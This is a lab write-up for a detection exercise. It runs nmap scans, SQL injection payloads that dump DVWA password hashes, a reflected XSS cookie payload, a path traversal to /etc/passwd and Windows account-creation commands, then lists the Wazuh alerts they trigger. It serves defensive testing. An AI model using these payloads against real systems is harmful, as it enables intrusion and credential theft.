# Attack steps

Everything here was run inside an isolated lab against machines I own. DVWA is built to be attacked for practice. Don't point any of this at systems you don't have permission to test.

DVWA security level: **Low**.

## 1. Recon with nmap

```bash
# Find live hosts on the lab subnet
nmap -sn 192.168.64.0/24

# Full TCP port scan of the Windows endpoint
nmap -p- 192.168.64.3
```

Result: on Windows, 65,534 of 65,535 ports were filtered by the firewall.

## 2. SQL injection (DVWA, SQL Injection page)

The "User ID" field is put straight into a query like:

```sql
SELECT first_name, last_name FROM users WHERE user_id = '$id';
```

Payloads, in order:

```text
1' OR '1'='1#                                   -> every row instead of one
1' UNION SELECT user, password FROM users#      -> usernames and password hashes
```

The query ends with `#` because MySQL's `-- ` comment needs a trailing space, which the form stripped (that caused a 500 error).

Result: five accounts (admin, gordonb, 1337, pablo, smithy) with their MD5 password hashes.

## 3. Reflected XSS (DVWA, XSS (Reflected) page)

```text
<script>alert(document.cookie)</script>
```

## 4. Path traversal (DVWA, File Inclusion page)

```text
?page=../../../../etc/passwd
```

## 5. Account changes on Windows (admin PowerShell)

Example commands (any throwaway username works):

```powershell
net user labtest P@ssw0rd123! /add     # Security event 4720: account created
net user labtest /delete               # Security event 4726: account deleted
```

## What to look for in Wazuh

- **Threat Hunting**, filtered on the Kali agent: web-attack alerts for SQL injection, XSS and the traversal attempt, built from the forwarded access log.
- **Windows agent events**: 4720 and 4726 from the Security channel, plus Sysmon process-creation events (event ID 1) for `net.exe`.
